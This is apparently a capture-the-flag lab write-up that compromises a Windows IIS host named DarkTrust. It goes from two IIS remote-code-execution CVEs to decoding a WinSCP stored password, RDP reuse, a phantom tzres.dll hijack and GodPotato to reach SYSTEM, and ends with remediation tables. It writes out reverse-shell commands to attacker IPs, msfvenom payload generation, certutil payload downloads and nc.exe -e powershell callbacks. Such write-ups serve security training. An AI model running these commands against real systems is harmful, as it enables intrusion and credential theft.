<img src="Images/DarkTrust%20-%20logo.png" width="240">

# Attack Chain

```
DarkTrust  (Windows Server · build 10.0.26100 · IIS 10.0 + RDP)
└─► CVE-2026-142748 (NemesIIS) → unauthenticated ASP.NET RCE → shell as svc_web
	↳ alt. foothold: CVE-2026-145705 (iis2bleed) → machineKey leak → forged ViewState RCE → shell as svc_web
	 └─► WinSCP.ini → reversible stored password → WinSCPDec.py → sarah cleartext creds
		  └─► RDP as sarah → interactive session
			   └─► CVE-2026-88235 (Trustfall) → arbitrary file copy as SYSTEM → phantom tzres.dll in System32\wbem → systeminfo trigger → shell as network service
				    └─► SeImpersonatePrivilege → GodPotato → shell as nt authority\system → root
```

---

# Table of Contents

- [Recon](#recon)
- [CVE-2026-142748 (NemesIIS)](#cve-2026-142748-nemesiis)
    - [Description of NemesIIS](#description-of-nemesiis)
    - [Shell as svc_web - NemesIIS](#shell-as-svc_web---nemesiis)
- [CVE-2026-145705 (iis2bleed)](#cve-2026-145705-iis2bleed)
    - [Description of iis2bleed](#description-of-iis2bleed)
    - [Shell as svc_web - iis2bleed](#shell-as-svc_web---iis2bleed)
- [WinSCP password extraction](#winscp-password-extraction)
- [RDP as sarah](#rdp-as-sarah)
- [CVE-2026-88235 (Trustfall)](#cve-2026-88235-trustfall)
- [Privilege Escalation](#privilege-escalation)
- [Impact](#impact)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---

# Recon

```
nmap -sVC 10.129.*.* -oA scans/darktrust

PORT     STATE SERVICE            VERSION
443/tcp  open  ssl/http           Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_ssl-date: TLS randomness does not represent time
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: DarkTrust Advisory
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
| Not valid before: 2026-12-10T05:40:49
|_Not valid after:  2126-12-10T05:50:44
| tls-alpn:
|_  http/1.1
3389/tcp open  ssl/ms-wbt-server?
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Domain_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Domain_Name: DarkTrust
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-15T19:43:37+00:00
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DarkTrust
| Not valid before: 2026-12-08T15:20:03
|_Not valid after:  2027-06-09T15:20:03
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

> [!NOTE]
> **Observations**
> 
> - Only 2 ports were opened, RDP and HTTPS
> - The version of IIS on port 443 was `10.0`
> - The host reported build `10.0.26100`, placing it on the Windows Server 2025 line


# CVE-2026-142748 (NemesIIS)

## Description of NemesIIS

`CVE-2026-142748`, nicknamed **NemesIIS**, is an unauthenticated remote code execution vulnerability affecting ASP.NET applications running on the .NET Framework. Because the flaw sits in how the ASP.NET request pipeline processes a crafted request, no authentication or prior foothold is needed: any client that can reach the IIS endpoint can trigger server-side code execution in the context of the application pool identity.

On DarkTrust the vulnerable site was exposed over HTTPS on port 443, so a single request chain was enough to land execution as the web service account.

Blog here : https://arcticwolf.com/resources/blog/nemesiis-cve-2026-142748-unauthenticated-remote-code-execution-in-asp-net-on-net-framework-exploited/ or here https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/

## Shell as `svc_web` - NemesIIS

We used [this](https://github.com/dinosn/CVE-2026-142748-htb-lab) poc to get a reverse shell on the target.

The PoC fetched a second stage from our listener, which executed in the context of the IIS application pool and connected back as `darktrust\svc_web`.

```
python3 poc.py --target https://10.129.*.* --insecure --shell 10.10.*.*:6767 --callback 10.10.*.*:4444
[*] second stage on port 4444, shell listener on port 6767
[*] second stage fetched by 10.129.*.*
[*] request answered: 500 Internal Server Error
[*] shell connected from 10.129.*.*

[*] shell is up: type commands, exit-shell to close
C:\>whoami
darktrust\svc_web
```

# CVE-2026-145705 (iis2bleed)

## Description of iis2bleed

A second critical vulnerability affected this version: `CVE-2026-145705`, nicknamed **iis2bleed** — a nod to Heartbleed, because it behaves in much the same way.

By abusing a stale cached response range, an unauthenticated attacker can read chunks of the IIS worker process heap. The target of interest is the ASP.NET `machineKey`, i.e. the `validationKey` and `decryptionKey` used to sign and encrypt ViewState. Once those keys leak, the attacker can forge a valid, properly signed `__VIEWSTATE` payload carrying a serialized .NET gadget (the kind `ysoserial` produces). The server trusts the signature, deserializes the payload, and runs the embedded command — turning a memory-disclosure bug into full RCE as the application pool identity.

This is an alternative foothold to NemesIIS that lands in the same place (`svc_web`).

## Shell as `svc_web` - iis2bleed

We used [this](https://github.com/thecybergeek/iis2bleed-research) poc this time. 

The exploit leaked the `machineKey` out of the worker heap, forged a signed ViewState against `/default.aspx`, and the deserialization gave us command execution.

```
python3 iis2bleed.py 10.129.*.* --lhost 10.10.*.* --lport 6767

[*] iis2bleed - CVE-2026-145705
[*] Target: https://10.129.*.*:443

[*] Step 1: Getting size of /index.html
[+] Vehicle size: 10456 bytes
[*] Step 2: Caching vehicle
[*] Step 3: Caching web.config via 8.3 name
    GET /WEB~1.CON -> 404
    GET /WEB~1.CON -> 404
[*] Step 4: Probing for stale range slot
[+] Stale slot confirmed
[*] Reading heap: 256 byte window (offset=10200)
[+] validationKey: C7B7A4D0E6F2489B...B6C7D8E9F0A1B2C3
[+] decryptionKey: A1B2C3D4E5F6A7B8...E7F8A9B0C1D2E3F4
[+] validation:    SHA1
[+] decryption:    3DES
[+] targetFramework: 4.0

[+] machineKey:
    validationKey=C7B7A4D0E6F2489BB31D4E83A0C5F6E7D8A9B0C1D2E3F4A5B6C7D8E9F0A1B2C3D4E5F6A7B8C9D0E1F2A3B4C5D6E7F8A9B0C1D2E3F4A5B6C7D8E9F0A1B2C3
    decryptionKey=A1B2C3D4E5F6A7B8C9D0E1F2A3B4C5D6E7F8A9B0C1D2E3F4
    validation=SHA1
    targetFramework=4.0 (legacy)

[*] Fetching __VIEWSTATEGENERATOR from /default.aspx
[+] __VIEWSTATEGENERATOR: CA0B0334
[*] Downloading ysoserial.exe...
[+] ysoserial.exe downloaded
[*] Forging ViewState (alg=SHA1, legacy=True)
[*] ysoserial unavailable or failed, using built-in template
[+] ViewState forged via built-in template (4284 chars)
[*] POSTing forged ViewState to /default.aspx
[*] Response: 500
[+] HTTP 500 - ViewState deserialized (command executed)

[*] Catch the shell: nc -lvnp 6767
```

```
penelope -p 6767

PS C:\Windows\System32\inetsrv> whoami
darktrust\svc_web
```

```
PS C:\Windows\System32\inetsrv> cat C:\Users\svc_web\Desktop\user.txt
<REDACTED>
```

# WinSCP password extraction

With a shell as `svc_web`, we enumerated installed software under `C:\Program Files` and found **WinSCP**.

```
PS C:\> ls 'Program Files'


    Directory: C:\Program Files


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         12/9/2026   3:13 AM                Common Files
d-----          4/1/2024  12:01 AM                Internet Explorer
d-----          4/1/2024  12:01 AM                ModifiableWindowsApps
d-----         12/9/2026   3:14 AM                VMware
d-r---         12/9/2026   3:57 AM                Windows Defender
d-----         12/9/2026   3:57 AM                Windows Defender Advanced Threat Protection
d-----          4/1/2024  12:01 AM                WindowsPowerShell
d-----         12/9/2026   7:25 AM                WinSCP
```

WinSCP stores saved sessions in `WinSCP.ini`, and it only _obfuscates_ stored passwords meaning it didn't encrypt them with any key the user controls, so the obfuscation was fully reversible offline.

```
PS C:\ls 'Program Files\WinSCP'


    Directory: C:\Program Files\WinSCP


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         11/9/2026   3:22 PM          37852 license.txt
-a----         11/9/2026   3:22 PM            361 readme.txt
-a----        11/11/2026   2:22 PM         248512 WinSCP.com
-a----        11/11/2026   2:22 PM       20417088 WinSCP.exe
-a----         12/9/2026   7:26 AM           9860 WinSCP.ini
```

The `WinSCP.ini` held a saved session for `sarah@dc.darktrust.htb`. Beyond the password, this also confirmed a domain controller (`dc.darktrust.htb`) existed on an internal AD.

```
PS C:\> cat 'Program Files\WinSCP\WinSCP.ini'

[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=<REDACTED>

<SNIP>
```

We decoded the obfuscated password offline with [this](https://gist.github.com/tijldeneut/69717c56de3e16e97516a1964fa49bfd) tool.

```
python3 WinSCPDec.py --pass '<REDACTED>' --user sarah --host dc.darktrust.htb
[+] Succes!
     <REDACTED>
```

# RDP as `sarah`

We reused `sarah`'s recovered credentials over RDP against the DarkTrust host.

```
xfreerdp /u:"sarah" /p:'<REDACTED>' /v:"10.129.*.*" /cert-ignore /drive:WORKSPACE,/workspace /drive:TOOLS,/opt/resources/windows /dynamic-resolution
```

We were prompted to enter the diagnostic data setting

![DarkTrust - rdp as sarah](Images/DarkTrust%20-%20rdp%20as%20sarah.png)

Continuing, and chosing 15 gave us a powershell session as `sarah`.

![DarkTrust - entering powershell session](Images/DarkTrust%20-%20entering%20powershell%20session.png)

# CVE-2026-88235 (Trustfall)

`CVE-2026-88235` (**Trustfall**) abuses the CBS Session COM class, which runs as `LocalSystem` and can be activated by any user holding the `INTERACTIVE` SID, which we had through our RDP session as `sarah`. Its `CreateExternalTransformerExecutor` method returns an executor object without validating the caller, and by feeding it an XML manifest referencing the `CopyData` plugin we obtained an **arbitrary file copy executed as SYSTEM**.

An arbitrary file copy is a _write_ primitive, not code execution on its own, so we turned it into a **phantom DLL hijack**. `systeminfo` (and other binaries that format time-zone data) loads `tzres.dll`, and the search resolves to `C:\Windows\System32\wbem\`, where that DLL is not present by default, so we could drop a new file there instead of overwriting a legitimate one. We built a malicious `tzres.dll` with `msfvenom`, copied it into `wbem\` through the SYSTEM-level copy primitive, then triggered the load by running `systeminfo`.

We first compiled the [PoC](https://github.com/crisprss/CVE-2026-88235)

```
x86_64-w64-mingw32-gcc -o poc.exe poc.c -lole32 -luuid -municode
```

And built the payload DLL used for the hijack

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST="10.10.*.*" LPORT=6767 -f dll -o tzres.dll
```

We staged both files on the target

```
PS C:\> certutil.exe -urlcache -f http://10.10.*.*/tzres.dll C:\Users\Public\tzres.dll
PS C:\> certutil.exe -urlcache -f http://10.10.*.*/poc.exe C:\Users\Public\poc.exe
```

Then invoked the copy primitive to drop the DLL into `wbem\` as SYSTEM:

```
PS C:\Users\Public> C:\Users\Public\poc.exe copy --src C:\Users\Public\tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
  operation:   copy
  type:        File
  src:         C:\Users\Public\tzres.dll
  dst:         C:\Windows\System32\wbem
  name:        tzres.dll
  run-root:    C:\Users\Public\poc-2784-13373765
  file-storage: C:\Users\Public\poc-2784-13373765\pseudo
  manifest:    C:\Users\Public\poc-2784-13373765\manifest.xml
  template:    C:\Users\Default\NTUSER.DAT (65536 bytes)
  ref-image:   C:\Users\Public\poc-2784-13373765\poc-ref
  CoInitializeEx                               0x00000000
  CoInitializeSecurity                         0x00000000
  CoCreateInstance(ICbsSession9)               0x00000000
  ICbsSession9::Initialize                     0x00000000
  CreateExternalTransformerExecutor            0x00000000
  Executor::Initialize                         0x00000000
  Executor::Install                            0x00000000
  Executor::Commit                             0x00000000
  [*] COPY DATA SUCCESS
  target-exists: yes
```

Now, we needed to execute `systeminfo` to trigger our payload.

The DLL was loaded by a process running as `nt authority\network service`, so the callback came back as that service account.

```
[+] [New Reverse Shell] =>  10.129.*.* WINDOWS 👤 nt authority\network service 😍️ Session ID <2>

(Penelope)─(Session [1])> session 2

C:\Windows\System32>whoami
nt authority\network service
```

# Privilege Escalation

Checking the privileges on the `network service` token showed `SeImpersonatePrivilege` enabled.

```
C:\Windows\System32>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

We staged `GodPotato` and `nc.exe`:

```
C:\Windows\System32> certutil.exe -urlcache -f http://10.10.*.*/GodPotato.exe C:\Users\Public\GodPotato.exe
C:\Windows\System32> certutil.exe -urlcache -f http://10.10.*.*/nc.exe C:\Users\Public\nc.exe
```

`GodPotato` abuses `SeImpersonatePrivilege` to coerce and impersonate a SYSTEM token, which we used to spawn a reverse shell:

```
C:\Windows\System32> C:\Users\Public\GodPotato.exe -cmd "C:\Users\Public\nc.exe 10.10.*.* 6767 -e powershell"
```

```
[+] [New Reverse Shell] =>  10.129.*.* WINDOWS 👤 nt authority\system 😍️ Session ID <3>

(Penelope)─(Session [2])> session 3

PS C:\Windows\System32> whoami
nt authority\system
```

```
PS C:\Windows\System32> cat C:\Users\Administrator\Desktop\root.txt
<REDACTED>
```

> [!TIP]
> **Machine rooted**

# Impact

| Finding                            | Severity | Impact                                                                                                                           |
| ---------------------------------- | -------- | -------------------------------------------------------------------------------------------------------------------------------- |
| CVE-2026-142748 (NemesIIS)         | Critical | Unauthenticated RCE on the public IIS endpoint, code execution as `svc_web` with no credentials required                         |
| CVE-2026-145705 (iis2bleed)        | Critical | Disclosure of the ASP.NET `machineKey` from worker heap, enabling forged ViewState and RCE as `svc_web`                          |
| WinSCP stored password             | High     | Cleartext recovery of a domain user's password, lateral movement to `sarah` and exposure of the internal AD (`dc.darktrust.htb`) |
| CVE-2026-88235 (Trustfall)         | High     | Arbitrary file write as SYSTEM via the CBS Session COM class, converted to code execution as `network service`                   |

# Remediation

|Finding|Remediation|
|---|---|
|CVE-2026-142748 (NemesIIS)|Apply the vendor patch, keep the .NET Framework and IIS up to date, and restrict exposure of the management endpoint|
|CVE-2026-145705 (iis2bleed)|Apply the vendor patch, rotate the `machineKey`, set an explicit per-app key and enforce ViewState MAC rather than the legacy SHA1/3DES configuration observed|
|WinSCP stored password|Do not store session passwords in `WinSCP.ini` on servers, prefer key-based auth or an OS credential store, and scope service accounts to least privilege|
|CVE-2026-88235 (Trustfall)|Apply the vendor patch, restrict COM activation of the CBS Session class, and tighten ACLs on `C:\Windows\System32\wbem` so non-admin users cannot write phantom DLLs|
|SeImpersonatePrivilege (GodPotato)|Minimise the number of service accounts holding `SeImpersonatePrivilege` and keep the host patched against token-impersonation coercion|

# Cleanup

| Artifact               | Location                             | Action    |
| ---------------------- | ------------------------------------ | --------- |
| Malicious `tzres.dll`  | `C:\Windows\System32\wbem\tzres.dll` | Delete    |
| Staged `tzres.dll`     | `C:\Users\Public\tzres.dll`          | Delete    |
| PoC binary             | `C:\Users\Public\poc.exe`            | Delete    |
| PoC run-root directory | `C:\Users\Public\poc-2784-13373765\` | Delete    |
| GodPotato              | `C:\Users\Public\GodPotato.exe`      | Delete    |
| Netcat                 | `C:\Users\Public\nc.exe`             | Delete    |
| Reverse shell sessions | Target processes                     | Terminate |



<div align="center">
  <img src="Images/DarkTrust%20-%20pwned.png" width="600" alt="DarkTrust has been Pwned">
</div>
